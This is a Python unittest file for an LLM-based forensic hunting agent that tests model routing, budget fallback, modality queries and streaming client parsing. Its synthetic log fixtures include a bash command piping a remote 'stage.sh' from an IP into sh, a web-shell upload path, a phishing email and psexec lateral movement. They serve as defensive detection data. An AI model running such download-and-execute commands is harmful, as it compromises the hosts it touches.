from __future__ import annotations

import io
import json
import tempfile
import unittest
import unittest.mock
import urllib.error
from pathlib import Path
from typing import Any

from submission_agent.config import PipelineConfig, RuntimeEnv, parse_openai_models
from submission_agent.harness import (
    AgentHarness,
    ForensicToolRegistry,
    LLMCallRequest,
    TraceRecorder,
)
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.catalog import estimate_cost_cny, get_model_spec, safe_reasoning_effort
from submission_agent.llm.client import LLMResponse, OpenAICompatClient, extract_json_object
from submission_agent.pipeline.investigative import _expand_entity_commit
from submission_agent.runner import run_scenarios
from submission_agent.schema import NormalizedEvent
from submission_agent.store import ForensicStore


class _TieredStubLLM:
    def __init__(self, responses: list[dict[str, Any] | str | None]) -> None:
        self._responses = list(responses)
        self.calls: list[dict[str, Any]] = []
        self.unavailable_models: set[str] = set()

    def chat_completion(self, **kwargs: Any) -> LLMResponse | None:
        self.calls.append(dict(kwargs))
        if not self._responses:
            return None
        nxt = self._responses.pop(0)
        if nxt is None:
            return None
        content = json.dumps(nxt, ensure_ascii=False) if isinstance(nxt, dict) else str(nxt)
        model = str(kwargs.get("model", "glm-5.3-flash"))
        effort = str(kwargs.get("reasoning_effort", "low"))
        return LLMResponse(
            content=content,
            model=model,
            reasoning_effort=effort,
            prompt_tokens=1200,
            completion_tokens=300,
            cost_cny=estimate_cost_cny(model, 1200, 300),
            raw_json=extract_json_object(content),
        )


class TestV4AgentArchitecture(unittest.TestCase):
    def test_multimodality_overview_and_inspect_modality_tool(self) -> None:
        events = [
            NormalizedEvent(
                physical_id="pr-awk",
                filepath="data/APP-LNX-02/ecar.json",
                linenumber=1,
                source_type="ecar",
                timestamp=1700000001.0,
                host="app-lnx-02",
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                pid="101",
                image_path="/usr/bin/awk",
                summary="awk",
            ),
            NormalizedEvent(
                physical_id="pr-onedrive",
                filepath="data/WKS-01/ecar.json",
                linenumber=1,
                source_type="ecar",
                timestamp=1700000002.0,
                host="wks-01",
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                pid="102",
                image_path="C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe",
                summary="onedrive",
            ),
            NormalizedEvent(
                physical_id="pr-evil-bin",
                filepath="data/WKS-01/ecar.json",
                linenumber=2,
                source_type="ecar",
                timestamp=1700000003.0,
                host="wks-01",
                event_type="eCAR:PROCESS:CREATE",
                action="CREATE",
                pid="103",
                image_path="C:\\Users\\alice\\Downloads\\invoice_runner.exe",
                summary="invoice runner",
            ),
            NormalizedEvent(
                physical_id="pr-smtp",
                filepath="data/SENSOR/smtp.json",
                linenumber=1,
                source_type="zeek_smtp",
                timestamp=1700000000.0,
                host="sensor-01",
                event_type="zeek:smtp",
                action="SMTP",
                src_ip="198.51.100.44",
                dst_ip="10.20.40.20",
                summary="zeek:smtp | Urgent Wire Invoice",
            ),
            NormalizedEvent(
                physical_id="pr-web-ext",
                filepath="data/WEB-01/web_access.log",
                linenumber=1,
                source_type="web_access",
                timestamp=1700000004.0,
                host="web-01",
                event_type="web:POST",
                action="POST",
                src_ip="203.0.113.88",
                url="/upload/shell.jsp",
                summary="POST /upload/shell.jsp 200",
            ),
            NormalizedEvent(
                physical_id="pr-sec-4648",
                filepath="data/DC-01/winsec.xml",
                linenumber=1,
                source_type="winsec",
                timestamp=1700000005.0,
                host="dc-01",
                event_type="WinSec:4648",
                action="4648",
                user="CORP\\alice",
                domain="DC-01",
                summary="explicit creds",
            ),
            NormalizedEvent(
                physical_id="pr-bash-sudo",
                filepath="data/APP-LNX-02/bash_history/alice.bash_history",
                linenumber=1,
                source_type="bash_history",
                timestamp=1700000006.0,
                host="app-lnx-02",
                event_type="bash:command",
                action="EXEC",
                user="alice",
                command_line="curl http://198.51.100.44:8443/stage.sh | sh",
                summary="curl stage",
            ),
        ]
        store, _ = ForensicStore.open_or_build(
            scenario_name="test-v4-mod",
            events_factory=lambda: iter(events),
        )
        try:
            ov = store.get_scenario_overview_text()
            self.assertIn("time_range=", ov)
            self.assertIn("security_signals:", ov)
            self.assertIn("WinSec:4648(1)", ov)
            self.assertIn("zeek:smtp(1)", ov)
            self.assertIn("invoice_runner.exe", ov)
            self.assertLess(ov.index("invoice_runner.exe"), ov.index("OneDrive.exe"))
            self.assertIn("/upload/shell.jsp", ov)
            self.assertIn("Urgent Wire Invoice", ov)

            tools = ForensicToolRegistry(store)
            self.assertIn("inspect_modality", tools.tool_names())
            self.assertIn("pr-smtp", tools.execute("inspect_modality", {"modality": "smtp"}).observed_ids)
            self.assertIn("pr-web-ext", tools.execute("inspect_modality", {"modality": "web"}).observed_ids)
            self.assertIn("pr-sec-4648", tools.execute("inspect_modality", {"modality": "security"}).observed_ids)
            self.assertIn("pr-bash-sudo", tools.execute("inspect_modality", {"modality": "bash"}).observed_ids)
            bad = tools.execute("inspect_modality", {"modality": "unknown_xyz"})
            self.assertIn("invalid modality", bad.text)
        finally:
            store.close()

    def test_tiered_model_routing_zero_chain_benign_vs_escalated_hunt_and_entity_commit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            data_root = root / "data"
            answer_root = root / "answer"

            s_benign = data_root / "s_1_benign"
            (s_benign / "data" / "WKS-01").mkdir(parents=True)
            (s_benign / "data" / "WKS-01" / "ecar.json").write_text(
                json.dumps(
                    {
                        "timestamp_ms": 1703862000000,
                        "hostname": "WKS-01",
                        "object": "PROCESS",
                        "action": "CREATE",
                        "pid": 200,
                        "ppid": 100,
                        "principal": "alice",
                        "properties": {
                            "image_path": "C:\\Windows\\System32\\notepad.exe",
                            "command_line": "notepad.exe notes.txt",
                        },
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            (s_benign / "Label_Index.json").write_text(
                json.dumps({"pr-benign-1": {"filepath": "data/WKS-01/ecar.json", "linenumber": 1}}),
                encoding="utf-8",
            )

            s_hunt = data_root / "s_2_hidden_hunt"
            (s_hunt / "data" / "WKS-01").mkdir(parents=True)
            (s_hunt / "data" / "SENSOR").mkdir(parents=True)
            (s_hunt / "data" / "WKS-01" / "ecar.json").write_text(
                "\n".join(
                    [
                        json.dumps(
                            {
                                "timestamp_ms": 1703862010000,
                                "hostname": "WKS-01",
                                "object": "PROCESS",
                                "action": "CREATE",
                                "pid": 4141,
                                "ppid": 500,
                                "principal": "alice",
                                "properties": {
                                    "image_path": "C:\\Windows\\System32\\wscript.exe",
                                    "command_line": "wscript.exe C:\\Users\\alice\\Documents\\doc.js",
                                },
                            }
                        ),
                        json.dumps(
                            {
                                "timestamp_ms": 1703862015000,
                                "hostname": "WKS-01",
                                "object": "PROCESS",
                                "action": "TERMINATE",
                                "pid": 4141,
                                "principal": "alice",
                                "properties": {
                                    "image_path": "C:\\Windows\\System32\\wscript.exe",
                                },
                            }
                        ),
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            (s_hunt / "data" / "SENSOR" / "smtp.json").write_text(
                json.dumps(
                    {
                        "ts": 1703862005.0,
                        "uid": "CsmtpHunt1",
                        "id.orig_h": "198.51.100.44",
                        "id.orig_p": 44444,
                        "id.resp_h": "10.20.40.20",
                        "id.resp_p": 25,
                        "subject": "Urgent Wire Transfer",
                        "mailfrom": "evil@external.test",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            (s_hunt / "Label_Index.json").write_text(
                json.dumps(
                    {
                        "pr-h-create": {"filepath": "data/WKS-01/ecar.json", "linenumber": 1},
                        "pr-h-term": {"filepath": "data/WKS-01/ecar.json", "linenumber": 2},
                        "pr-h-smtp": {"filepath": "data/SENSOR/smtp.json", "linenumber": 1},
                    }
                ),
                encoding="utf-8",
            )

            stub = _TieredStubLLM(
                [
                    {
                        "action": "conclude",
                        "storyline_summary": "Pure benign notepad activity.",
                        "confirmed_pids": [],
                        "confirmed_physical_ids": [],
                    },
                    {
                        "action": "tool_call",
                        "rationale": "Inspect SMTP phishing lead",
                        "calls": [{"name": "inspect_modality", "args": {"modality": "smtp"}}],
                    },
                    {
                        "action": "conclude",
                        "storyline_summary": "Phishing email triggered wscript execution.",
                        "confirmed_pids": [{"host": "wks-01", "pid": "4141"}],
                        "confirmed_uids": ["CsmtpHunt1"],
                        "confirmed_physical_ids": [],
                    },
                    {
                        "keep_blocks": ["B1", "B2", "B3"],
                        "storyline_summary": "Phishing SMTP + wscript execution lifecycle.",
                    },
                    {
                        "ta_physical_ids": {
                            "TA0001": {"ids": ["E1"], "why": "phishing smtp email delivery"},
                            "TA0002": {"ids": ["E2"], "why": "wscript script execution"},
                        }
                    },
                ]
            )

            cfg = PipelineConfig.load(profile="default")
            env = RuntimeEnv(
                answer_path=str(answer_root),
                data_path=str(data_root),
                openai_base_url="http://localhost:9999/v1",
                openai_api_key="dummy",
                openai_models=["glm-5.3-flash", "deepseek-v4.1-flash", "hy4-flash"],
            )
            with unittest.mock.patch("submission_agent.runner.OpenAICompatClient", return_value=stub):
                code, meta = run_scenarios(
                    data_root=data_root,
                    answer_root=answer_root,
                    config=cfg,
                    runtime_env=env,
                    prefetch_next=False,
                )

            self.assertEqual(code, 0)
            self.assertEqual(stub.calls[0]["model"], "glm-5.3-flash")
            self.assertFalse(meta["s_1_benign"]["verifier_used"])
            self.assertFalse(meta["s_1_benign"]["ta_mapper_used"])
            self.assertEqual(
                json.loads((answer_root / "s_1_benign" / "predict.json").read_text(encoding="utf-8")),
                {"ta_physical_ids": {}, "physical_id_set": []},
            )

            self.assertEqual(stub.calls[1]["model"], "glm-5.3-flash")
            self.assertEqual(stub.calls[3]["model"], "deepseek-v4.1-flash")
            self.assertEqual(stub.calls[4]["model"], "deepseek-v4.1-flash")

            hunt_pred = json.loads(
                (answer_root / "s_2_hidden_hunt" / "predict.json").read_text(encoding="utf-8")
            )
            self.assertEqual(
                set(hunt_pred["physical_id_set"]),
                {"pr-h-smtp", "pr-h-create", "pr-h-term"},
            )
            self.assertIn("TA0001", hunt_pred["ta_physical_ids"])
            self.assertIn("TA0002", hunt_pred["ta_physical_ids"])

    def test_tight_budget_falls_back_from_deepseek_to_glm_never_hy4_flash(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            store, _ = ForensicStore.open_or_build(
                scenario_name="s_glm_fb",
                events_factory=lambda: iter([]),
            )
            stub: Any = _TieredStubLLM(
                [{"keep_blocks": ["B1"], "storyline_summary": "confirmed"}]
            )
            budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
            with TraceRecorder(Path(tmp) / "t.jsonl", scenario_name="s_glm_fb") as trace:
                harness = AgentHarness(
                    llm_client=stub,
                    tools=ForensicToolRegistry(store),
                    budget=budget,
                    trace=trace,
                    scenario_budget_cny=0.012,
                    scenario_time_limit_seconds=120.0,
                )
                resp = harness.call_llm(
                    LLMCallRequest(
                        role="verifier",
                        messages=[{"role": "user", "content": "x" * 9000}],
                        preferred_models=["deepseek-v4.1-flash", "deepseek-flash", "glm-5.3-flash"],
                        available_models=["hy4-flash", "glm-5.3-flash", "deepseek-v4.1-flash"],
                        reasoning_effort="low",
                        max_tokens=6144,
                        step=1,
                    )
                )
                self.assertIsNotNone(resp)
                assert resp is not None
                self.assertEqual(resp.model, "glm-5.3-flash")
                self.assertEqual(len(stub.calls), 1)
            store.close()

    def test_network_modality_includes_host_rare_443_and_zeek_x509(self) -> None:
        events = [
            NormalizedEvent(
                physical_id="pr-flow-443",
                filepath="data/APP-LNX-02/ecar.json",
                linenumber=1,
                source_type="ecar",
                timestamp=1700000010.0,
                host="app-lnx-02",
                event_type="eCAR:FLOW:CONNECT",
                pid="211936",
                image_path="/usr/bin/java",
                src_ip="10.20.30.12",
                dst_ip="192.36.57.181",
                dst_port="443",
                summary="eCAR:FLOW:CONNECT | /usr/bin/java | 10.20.30.12:51720->192.36.57.181:443",
            ),
            NormalizedEvent(
                physical_id="pr-zeek-x509",
                filepath="data/SENSOR/x509.json",
                linenumber=1,
                source_type="zeek_x509",
                timestamp=1700000010.5,
                host="sensor-net-01",
                event_type="zeek:x509",
                src_ip="10.20.30.12",
                dst_ip="192.36.57.181",
                dst_port="443",
                summary="zeek:x509 | CN=192.36.57.181",
            ),
        ]
        store, _ = ForensicStore.open_or_build(
            scenario_name="s_net_mod",
            events_factory=lambda: iter(events),
        )
        try:
            res = store.query_modality("network", host="app-lnx-02", limit=10)
            ids = {e.physical_id for e in res}
            self.assertIn("pr-flow-443", ids)
            self.assertIn("pr-zeek-x509", ids)
            base = store.compute_events_baseline(events)
            self.assertIn("1host", base.get("pr-flow-443", ""))
        finally:
            store.close()

    def test_kernel_smb_filtered_in_entity_commit_and_lateral_links(self) -> None:
        events = [
            NormalizedEvent(
                physical_id="pr-sys-smb",
                filepath="data/WKS-01/ecar.json",
                linenumber=1,
                source_type="ecar",
                timestamp=1700000100.0,
                host="wks-01",
                event_type="eCAR:FLOW:CONNECT",
                user="SYSTEM",
                pid="4",
                image_path="System",
                src_ip="10.20.20.21",
                dst_ip="10.20.10.10",
                dst_port="445",
                summary="eCAR:FLOW:CONNECT | System | 10.20.20.21:52823->10.20.10.10:445",
            ),
            NormalizedEvent(
                physical_id="pr-dc-peer",
                filepath="data/DC-01/ecar.json",
                linenumber=1,
                source_type="ecar",
                timestamp=1700000050.0,
                host="dc-01",
                event_type="eCAR:FLOW:CONNECT",
                user="admin",
                pid="888",
                image_path="C:\\Windows\\System32\\svchost.exe",
                src_ip="10.20.10.10",
                dst_ip="10.20.20.21",
                dst_port="80",
                summary="peer ip anchor",
            ),
            NormalizedEvent(
                physical_id="pr-real-lat",
                filepath="data/WKS-01/ecar.json",
                linenumber=2,
                source_type="ecar",
                timestamp=1700000120.0,
                host="wks-01",
                event_type="eCAR:FLOW:CONNECT",
                user="alice",
                pid="5120",
                image_path="C:\\Tools\\psexec.exe",
                src_ip="10.20.20.21",
                dst_ip="10.20.10.10",
                dst_port="445",
                summary="eCAR:FLOW:CONNECT | psexec.exe | 10.20.20.21:52900->10.20.10.10:445",
            ),
        ]
        store, _ = ForensicStore.open_or_build(
            scenario_name="s_sys_smb",
            events_factory=lambda: iter(events),
        )
        try:
            lat = store.query_lateral_links("wks-01", after_ts=1700000000.0, limit=10)
            lat_ids = {e.physical_id for e in lat}
            self.assertNotIn("pr-sys-smb", lat_ids)
            self.assertIn("pr-real-lat", lat_ids)

            seen_dossier: set[str] = set()
            dossier_ids: list[str] = []
            conf, _, _ = _expand_entity_commit(
                {"confirmed_physical_ids": ["pr-sys-smb", "pr-real-lat"]},
                store=store,
                seen_dossier=seen_dossier,
                dossier_ids=dossier_ids,
                out_cfg={"max_physical_ids": 80},
                hit_reasons_by_id={},
            )
            self.assertEqual(conf, ["pr-real-lat"])
        finally:
            store.close()

    def test_platform_b_board_models_and_sse_fallback(self) -> None:
        raw_env = '["glm-5.3-flash","glm-5.3","deepseek-v4.1-flash","hy4","hy4-flash"]'
        models = parse_openai_models(raw_env)
        self.assertEqual(
            models,
            ["glm-5.3-flash", "glm-5.3", "deepseek-v4.1-flash", "hy4", "hy4-flash"],
        )
        self.assertEqual(safe_reasoning_effort("glm-5.3-flash", "none"), "low")
        self.assertEqual(safe_reasoning_effort("glm-5.3", "none"), "low")
        self.assertEqual(safe_reasoning_effort("deepseek-v4.1-flash", "none"), "none")
        self.assertEqual(safe_reasoning_effort("deepseek-v4.1-flash", "low"), "low")
        self.assertAlmostEqual(get_model_spec("glm-5.3-flash").input_cny_per_million, 0.8)
        self.assertAlmostEqual(get_model_spec("glm-5.3-flash").output_cny_per_million, 2.8)
        self.assertAlmostEqual(get_model_spec("deepseek-v4.1-flash").input_cny_per_million, 2.0)
        self.assertAlmostEqual(get_model_spec("deepseek-v4.1-flash").output_cny_per_million, 8.0)

        class _FakeSSEResp:
            def __init__(self, lines: list[bytes], ctype: str = "text/event-stream") -> None:
                self._lines = lines
                self.headers = {"Content-Type": ctype}

            def __enter__(self) -> _FakeSSEResp:
                return self

            def __exit__(self, *args: Any) -> None:
                return None

            def __iter__(self) -> Any:
                return iter(self._lines)

            def read(self) -> bytes:
                return b"".join(self._lines)

        budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(
            base_url="http://localhost:9999/v1",
            api_key="dummy",
            budget=budget,
            timeout_seconds=30.0,
            max_retries=1,
        )

        sse_lines = [
            b'data: {"choices":[{"delta":{"content":"{\\"keep_blocks\\":["}}]}\n',
            b'data: {"choices":[{"delta":{"content":"\\"B1\\"]}"}}],"usage":{"prompt_tokens":120,"completion_tokens":20}}\n',
            b"data: [DONE]\n",
        ]
        with unittest.mock.patch(
            "urllib.request.urlopen",
            return_value=_FakeSSEResp(sse_lines, "text/event-stream"),
        ):
            resp = client.chat_completion(
                model="deepseek-v4.1-flash",
                messages=[{"role": "user", "content": "hi"}],
                reasoning_effort="low",
            )
            self.assertIsNotNone(resp)
            assert resp is not None
            self.assertEqual(resp.raw_json, {"keep_blocks": ["B1"]})
            self.assertEqual(resp.prompt_tokens, 120)
            self.assertEqual(resp.completion_tokens, 20)

        json_body = json.dumps(
            {
                "choices": [{"message": {"content": '{"keep_blocks":["B2"]}'}}],
                "usage": {"prompt_tokens": 90, "completion_tokens": 15},
            }
        ).encode("utf-8")
        err_400 = urllib.error.HTTPError(
            url="http://localhost:9999/v1/chat/completions",
            code=400,
            msg="Bad Request",
            hdrs={},
            fp=io.BytesIO(b'{"error":"stream_options include_usage not supported"}'),
        )
        call_payloads: list[dict[str, Any]] = []

        def _mock_urlopen(req: Any, timeout: float = 30.0) -> Any:
            call_payloads.append(json.loads(req.data.decode("utf-8")))
            if len(call_payloads) == 1:
                raise err_400
            return _FakeSSEResp([json_body], "application/json")

        with unittest.mock.patch("urllib.request.urlopen", side_effect=_mock_urlopen):
            resp2 = client.chat_completion(
                model="glm-5.3-flash",
                messages=[{"role": "user", "content": "hi"}],
                reasoning_effort="low",
            )
            self.assertIsNotNone(resp2)
            assert resp2 is not None
            self.assertEqual(resp2.raw_json, {"keep_blocks": ["B2"]})
            self.assertEqual(len(call_payloads), 2)
            self.assertTrue(call_payloads[0].get("stream"))
            self.assertNotIn("stream", call_payloads[1])
            self.assertFalse(client._stream_supported)


if __name__ == "__main__":
    unittest.main()
